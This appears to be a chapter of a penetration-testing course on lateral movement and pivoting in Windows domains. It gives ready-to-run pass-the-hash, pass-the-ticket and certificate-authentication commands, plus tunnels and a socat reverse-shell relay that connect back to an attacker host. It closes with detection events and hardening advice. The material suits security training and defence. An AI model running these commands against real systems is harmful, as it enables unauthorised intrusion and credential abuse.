---
title: "Lateral Movement, Pivoting, Tunneling & Port Forwarding"
description: "Complete network traversal and lateral movement playbook: PtH, PtT, Pass-the-Certificate (PKINIT), SSH forwarding, Ligolo-ng, Chisel, Sshuttle, Socat, netsh portproxy, double pivoting, covert DNS/ICMP tunnels, detection, and hardening."
chapter: 8
phase: "Lateral Movement"
difficulty: "intermediate"
order: 8
tags: ["pivoting", "tunneling", "ligolo-ng", "chisel", "ssh", "pth", "ptt", "lateral-movement"]
relatedLinks:
  - label: "DevHub — HTB Walkthrough"
    href: "/labs/devhub/"
  - label: "Active Directory Under the Hood"
    href: "/blog/active-directory-domain-authentication/"
---

## Mental Model

Enterprise networks segment **DMZs, workstations, internal server VLANs, and Tier 0 management networks**. **Lateral movement** answers *how you authenticate* to the next host; **pivoting** answers *how you route packets* through dual-homed compromised hosts to reach subnets that your operator host cannot reach directly.

```text
Operator Box ──[ Tunnel / SOCKS / TUN ]──> Pivot Host (Dual-Homed) ──> Internal Subnet (172.16.x.0/24)
```

---

## 1. Lateral Movement Without Plaintext Passwords

### Pass-the-Hash (PtH — NTLM)

NTLM never sends the plaintext password across the wire; challenge-response proves knowledge of the **NT hash**. Having the NT hash grants full NTLM authentication wherever signing/restrictions allow.

```bash
# Command execution via SMB / WMI / WinRM / Task Scheduler
nxc smb <TARGET_IP> -u Administrator -H <NT_HASH> -x "whoami"
impacket-psexec -hashes :<NT_HASH> <DOMAIN>/Administrator@<TARGET_IP>   # Drops service binary (loud!)
impacket-smbexec -hashes :<NT_HASH> <DOMAIN>/Administrator@<TARGET_IP>  # Semi-interactive, no binary drop
impacket-wmiexec -hashes :<NT_HASH> <DOMAIN>/Administrator@<TARGET_IP>  # Uses WMI (quieter than psexec)
impacket-atexec -hashes :<NT_HASH> <DOMAIN>/Administrator@<TARGET_IP> "whoami"  # Scheduled Task (one-shot)
evil-winrm -i <TARGET_IP> -u Administrator -H <NT_HASH>

# RDP via Restricted Admin Mode (requires DisableRestrictedAdmin = 0 on target)
xfreerdp3 /v:<TARGET_IP> /u:Administrator /pth:<NT_HASH> /d:<DOMAIN>
```

### Pass-the-Ticket (PtT — Kerberos)

Inject a stolen `.kirbi` (Windows/Rubeus) or `.ccache` (Linux/Impacket) Kerberos ticket directly into the session. **Always use FQDNs matching the SPN—never raw IPs.**

```bash
# Linux: convert .kirbi <-> .ccache and authenticate with Kerberos (-k -no-pass)
impacket-ticketConverter ticket.kirbi ticket.ccache
export KRB5CCNAME=$(pwd)/ticket.ccache
impacket-wmiexec -k -no-pass <DOMAIN>/<USER>@<TARGET_FQDN>
evil-winrm -i <TARGET_FQDN> -r <DOMAIN>
```

```cmd
# Windows: inject ticket into current logon session
Rubeus.exe ptt /ticket:ticket.kirbi
klist
dir \\<DC_FQDN>\C$
```

### Pass-the-Certificate (PKINIT / UnPAC-the-Hash)

When a `.pfx` certificate is obtained (AD CS ESC1–ESC8 or machine cert store), request a TGT via **PKINIT** and recover the NT hash automatically:

```bash
certipy-ad auth -pfx user.pfx -dc-ip <DC_IP>
```

---

## 2. Pivoting Tool Comparison

| Tool | Transport | Speed & UX | Best Scenario |
|---|---|---|---|
| **`ligolo-ng`** | Virtual TUN + TLS | **Fastest, no `proxychains` needed** | Default modern choice for multi-subnet labs & engagements |
| **SSH (`-L`/`-R`/`-D`)** | SSH | Very fast, native | When SSH access exists on Linux/Windows pivot |
| **`chisel`** | HTTP/WebSocket | Fast, firewall-friendly | When only HTTP/HTTPS egress is permitted |
| **`sshuttle`** | SSH + transparent proxy | Easy, auto-routes subnets | Linux-to-Linux transparent subnet routing |
| **`socat`** | Raw TCP/UDP relay | Minimal | Quick single-port or reverse-shell relay |
| **`netsh` / `plink.exe`** | Built-in Windows / SSH | Zero drop (`netsh`) | Windows pivot without uploading third-party tools |

---

## 3. SSH Port Forwarding & Dynamic SOCKS5

```bash
# Local Forward (-L): map internal 127.0.0.1:8888 to your local 127.0.0.1:8888
ssh -L 8888:127.0.0.1:8888 user@<PIVOT_IP>

# Remote / Reverse Forward (-R): expose a port from target network back to your box
ssh -R 9000:127.0.0.1:8000 user@<ATTACKER_IP>

# Dynamic SOCKS5 Proxy (-D): route any TCP tool through proxychains4
ssh -D 1080 -N -f user@<PIVOT_IP>
# Ensure /etc/proxychains4.conf ends with: socks5 127.0.0.1 1080
proxychains4 nmap -sT -Pn -p 445,3389,5985 <INTERNAL_IP>
```

> **Note:** Always pass **`-sT`** (TCP Connect) and **`-Pn`** (skip ping) through SOCKS5—raw SYN packets (`-sS`) and ICMP pings cannot traverse SOCKS proxies.

---

## 4. Ligolo-ng (Native TUN Routing — Recommended)

Unlike SOCKS proxies, **Ligolo-ng** creates a virtual kernel TUN interface (`ligolo`), allowing `nmap`, `nxc`, `bloodhound`, and `evil-winrm` to run **natively** against internal CIDRs with zero `proxychains` overhead.

```bash
# Attacker: create TUN device & start TLS proxy server
sudo ip tuntap add user $USER mode tun ligolo
sudo ip link set ligolo up
./proxy -selfcert

# Pivot target (Linux/Windows): connect agent back to attacker
./agent -connect <ATTACKER_IP>:11601 -ignore-cert

# Inside Ligolo proxy console:
ligolo-ng » session          # Select connected agent
ligolo-ng » ifconfig         # Inspect pivot's internal interfaces & subnets
ligolo-ng » start            # Start tunnel

# Attacker (new terminal): route internal CIDR through ligolo TUN
sudo ip route add 172.16.5.0/24 dev ligolo

# Reverse listener inside Ligolo (catch reverse shells from internal subnet!)
ligolo-ng » listener_add --addr 0.0.0.0:4444 --to 127.0.0.1:4444 --tcp
```

---

## 5. Chisel, Double Pivoting, `netsh`, `socat` & Covert Tunnels

### Chisel (Reverse SOCKS5 over HTTP/WebSocket)

```bash
# Attacker: start reverse server
./chisel server --reverse -p 8000

# Pivot target: connect back & expose SOCKS5 on attacker 127.0.0.1:1080
./chisel client <ATTACKER_IP>:8000 R:socks

# Single-port reverse forward over Chisel
./chisel client <ATTACKER_IP>:8000 R:9090:172.16.5.10:8080
```

### Double Pivoting (`Attacker -> Pivot A -> Pivot B -> Internal`)

```text
Attacker ──> Pivot A (10.10.x.x) ──> Pivot B (172.16.1.x) ──> Target (172.16.2.x)
```

In Ligolo-ng, add a listener on Pivot A (`listener_add --addr 0.0.0.0:11601 --to 127.0.0.1:11601 --tcp`), point Pivot B's agent at `Pivot_A_IP:11601`, switch sessions, and add `sudo ip route add 172.16.2.0/24 dev ligolo`.

### Windows Built-In `netsh` Port Forwarding & `socat` Relay

```cmd
# Requires Admin on Windows pivot
netsh interface portproxy add v4tov4 listenport=8080 listenaddress=0.0.0.0 connectport=80 connectaddress=172.16.5.10
netsh interface portproxy show all
# Cleanup:
netsh interface portproxy delete v4tov4 listenport=8080 listenaddress=0.0.0.0
```

```bash
# Lightweight TCP relay with socat
socat TCP4-LISTEN:8443,fork TCP4:<ATTACKER_IP>:4444
```

### Restrictive Egress: DNS & ICMP Tunneling

When all TCP egress is blocked, DNS (`dnscat2` / `iodine` over UDP `53`) or ICMP (`ptunnel-ng`) provide low-bandwidth fallback channels—at the cost of elevated DNS query-length/entropy anomalies.

---

## 6. Mechanics, Limits & Defensive Telemetry

### Authentication Material and Lateral Controls
- **Pass-the-Hash:** A captured NT hash can satisfy NTLMv2 authentication because the client computes the response from the hash. It does not work for Kerberos-only accounts/services or where NTLM is blocked, and it does not reveal the plaintext password. Target authorization still depends on the hash's account privileges. SMB/LDAP signing stops relay but not direct pass-the-hash authentication; **Protected Users** restricts NTLM and other weak delegation/credential exposure for its members, and disabling NTLM reduces the surface. `psexec` creates a service and drops a binary (loud); `wmiexec` uses WMI and leaves WMI/process artifacts; `atexec` creates a scheduled task; `evil-winrm` uses WinRM and PowerShell logging. The "quieter" label is relative, not invisible.
- **Pass-the-Ticket:** A TGT can request service tickets for many services until it expires/is revoked; a service ticket only authenticates to the specific service/SPN it was issued for (subject to service behavior and delegation). Tickets are cached per logon session; injecting into the wrong session or using an IP instead of the SPN hostname causes Kerberos to fail or fall back to NTLM. Ticket encryption type, PAC signatures, and `krbtgt` rotation affect validity; forged tickets (Golden/Silver) require the relevant keys. Credential Guard protects TGT keys in VTL1; it does not make stolen tickets useless if they are already in an attacker's hands.
- **PKINIT/UnPAC-the-Hash:** AD CS-issued certificates authenticate via PKINIT and, depending on the KDC configuration and certificate/account settings, can yield a TGT and NT hash (`UnPAC-the-Hash` obtains the hash from the PAC credential info when the account has RC4 keys/`msDS-SupportedEncryptionTypes` permits). The certificate must be valid for authentication (EKU, SAN, template permissions, CA trust) and the account must be enabled. Certificate theft (PFX, machine cert store, DPAPI-protected keys) is a credential-theft path in its own right, which is why AD CS hardening and certificate protection matter.

### Tunneling and Routing Mechanics
- **SSH forwarding:** `-L local:host:port` listens on the SSH client and forwards through the SSH server; `-R` listens on the SSH server side and forwards to a destination reachable from the client; `-D` exposes a SOCKS proxy. `GatewayPorts` controls whether remote forwards bind to non-loopback interfaces; `AllowTcpForwarding` and `PermitOpen` can restrict them. SOCKS carries TCP (and optionally UDP via SOCKS5), not ICMP; tools that require raw packets fail unless wrapped (e.g., `proxychains`/SOCKS-aware tools) or replaced by a TUN-based tunnel.
- **Ligolo-ng:** The agent creates a connection from the pivot to the proxy; the proxy exposes a TUN interface and routes chosen subnets through the selected session. The attacker must add OS routes (`ip route add ... dev ligolo`) and, for reverse connections from the internal network, configure a listener on the agent side. Routing changes affect the attacker host, so isolate routes per session and remove them during cleanup. The agent runs with the pivot user's privileges; installing a TUN device/agent on Windows may require elevated rights depending on the implementation. The proxy's TLS certificate validation (`-selfcert`/`-ignore-cert`) is a lab convenience, not a production security control.
- **Chisel/HTTP tunnels:** Chisel carries a multiplexed protocol over HTTP/WebSocket; reverse mode requires the server to allow reverse connections, and SOCKS or specific port forwards are configured on the client. It blends with web traffic but creates distinctive long-lived WebSocket/HTTP patterns and TLS/SNI mismatch anomalies. Firewalls with TLS inspection or application proxies may block or log it.
- **`netsh portproxy`:** Uses the Windows IP Helper service and stores `v4tov4`/`v6tov4` entries in the registry (`HKLM\SYSTEM\CurrentControlSet\Services\PortProxy\...`). It is a simple TCP relay, not anonymization; Windows Firewall rules must allow the listening port, and the entry persists until deleted. It does not provide authentication or encryption.
- **Double pivoting:** Each hop expands the routing path and failure points. TUN/session-based tools (Ligolo) can chain agents by listening on a pivot for the next agent; SOCKS chains require proxy chaining or nested forwards. Name resolution and Kerberos SPNs must still match the final target host, not the pivot; DNS resolution through tunnels needs explicit configuration (hosts file, resolver, or DNS-over-TCP) or tools may query the wrong resolver.
- **DNS/ICMP tunnels:** These encode data in DNS queries/responses or ICMP payloads, often with an authoritative domain controlled by the attacker. They are low-bandwidth and high-latency, and require outbound DNS/ICMP egress. Detection includes anomalous query volumes/lengths/entropy, unusual record types (TXT/NULL), repeated subdomains, high-volume ICMP payloads, and DNS queries to atypical/unpopular domains. Encrypted DNS or DNS filtering can constrain them.

### Telemetry & Detection
Lateral movement creates authentication and network telemetry: Windows `4624` logon type 3 (network) and type 10 (RDP), type 9 (NewCredentials/Restricted Admin-ish), `4625` failures, `4648` explicit credentials, `4672` special privileges, `4768`/`4769` Kerberos requests, `5140`/`5145` share access, service creation `7045`/`4697`, scheduled task creation (Task Scheduler operational logs / Sysmon), WMI activity, and PowerShell/WinRM logs. Network flow records show unusual SMB/RDP/WinRM/tunnel connections across segments. Defenders should baseline admin workstations and Tier-0 access, block workstation-to-workstation administrative ports, enforce LAPS and tiered administration, disable NTLM where possible, and alert on new portproxy entries or long-lived outbound WebSocket tunnels. Limits: legitimate admin activity and monitoring agents generate similar events; compromised credentials within their normal scope may look authorized until behavior/timing/asset anomalies are correlated.

---

## 7. Detection, Hardening & References

- **Event ID `4624` (`Logon Type 3` / `9`) & `4672`:** Monitor cross-workstation admin logons and abnormal `NtLmSsp` activity.
- **PortProxy Registry Key:** Alert on modifications to `HKLM\SYSTEM\CurrentControlSet\Services\PortProxy\v4tov4`.
- **Hardening:** Deploy **LAPS** (unique local admin passwords), **Protected Users** security group, **Tier 0/1/2** admin separation, and host firewalls blocking workstation-to-workstation SMB/WinRM/RDP; restrict outbound DNS/ICMP where not needed and monitor for anomalous resolution/TXT patterns.

- Ligolo-ng — [Official Documentation](https://docs.ligolo.ng/)
- Microsoft Learn — [Remote Credential Guard (and Restricted Admin mode comparison)](https://learn.microsoft.com/en-us/windows/security/identity-protection/remote-credential-guard)
- Microsoft Learn — [Protected Users Security Group](https://learn.microsoft.com/en-us/windows-server/security/credentials-protection-and-management/protected-users-security-group)
- MITRE ATT&CK — [T1550: Use Alternate Authentication Material](https://attack.mitre.org/techniques/T1550/) & [T1572: Protocol Tunneling](https://attack.mitre.org/techniques/T1572/)
